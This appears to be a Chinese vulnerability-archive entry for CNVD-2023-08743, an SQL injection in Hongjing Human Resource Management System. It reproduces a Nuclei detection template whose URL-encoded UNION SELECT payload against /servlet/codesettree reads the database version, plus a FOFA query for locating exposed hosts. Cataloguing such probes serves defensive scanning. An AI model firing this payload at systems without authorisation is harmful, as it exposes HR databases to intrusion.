---
title: 'CNVD-2023-08743: Hongjing Human Resource Management System - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongjing Human Resource Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-08743.yaml
biupoc_url: https://poc.biu.life/ti/u8hAdI4Kf1dsJ0kcdNJGAsJO3_uzGXIMMEIqxJ-d8aGsQYZfuxDYNyuEtidr5PMxaia1Dlc3qy9lZju8tLSJ5CXv4YhAXx6ZCePUljJxE2CNtcbP81yigLJDLI2ao0efV4M
references:
- https://pentest-tools.com/vulnerabilities-exploits/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743_1441
- https://s4e.io/tools/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://www.secrss.com/articles/54590
- https://cn-sec.com/archives/1861976.html
- https://download.sangfor.com.cn/a2b804757c2945f4964704dffd382ef8.pdf
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
- https://stack.chaitin.com/vuldb/detail?id=d9dbe920-46b9-47eb-91b2-a10892a250ea
- https://www.henry4e36.top/index.php/archives/162.html
- https://blog.csdn.net/qq_41904294/article/details/130944159
---

# CNVD-2023-08743: Hongjing Human Resource Management System - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u8hAdI4Kf1dsJ0kcdNJGAsJO3_uzGXIMMEIqxJ-d8aGsQYZfuxDYNyuEtidr5PMxaia1Dlc3qy9lZju8tLSJ5CXv4YhAXx6ZCePUljJxE2CNtcbP81yigLJDLI2ao0efV4M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongjing Human Resource Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the categories of Hongjing Human Resource Management System, from which attackers can obtain sensitive database information.

## PoC

```yaml
id: CNVD-2023-08743

info:
  name: Hongjing Human Resource Management System - SQL Injection
  author: SleepingBag945
  severity: critical
  description: There is a SQL injection vulnerability in the categories of Hongjing Human Resource Management System, from which attackers can obtain sensitive database information.
  reference:
    - https://www.henry4e36.top/index.php/archives/162.html
    - https://blog.csdn.net/qq_41904294/article/details/130944159
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="人力资源信息管理系统"
  tags: cnvd2023,cnvd,hongjing,hcm,sqli,vuln

http:
  - raw:
      - |
        GET /servlet/codesettree?flag=c&status=1&codesetid=1&parentid=-1&categories=~31~27~20union~20all~20select~20~27hongjing~27~2c~40~40version~2d~2d HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(header,"text/xml")'
          - 'contains_all(body,"TreeNode id=\"hongjing","SQL Server")'
        condition: and
# digest: 4b0a00483046022100833fa4c2e42e2ca8d41372b39569f28c93c64a28998f638c923681d73ff95c2f022100c54339b8e790fcf2c72b283332363e822efe9a68a07b935d7e2d61d664b26b7c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2023-08743-hongjing-human-resource-management-system-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2023-08743-hongjing-human-resource-management-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-08743.yaml
- https://pentest-tools.com/vulnerabilities-exploits/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743_1441
- https://s4e.io/tools/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://www.secrss.com/articles/54590
- https://cn-sec.com/archives/1861976.html
- https://download.sangfor.com.cn/a2b804757c2945f4964704dffd382ef8.pdf
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
- https://stack.chaitin.com/vuldb/detail?id=d9dbe920-46b9-47eb-91b2-a10892a250ea
- https://www.henry4e36.top/index.php/archives/162.html
- https://blog.csdn.net/qq_41904294/article/details/130944159
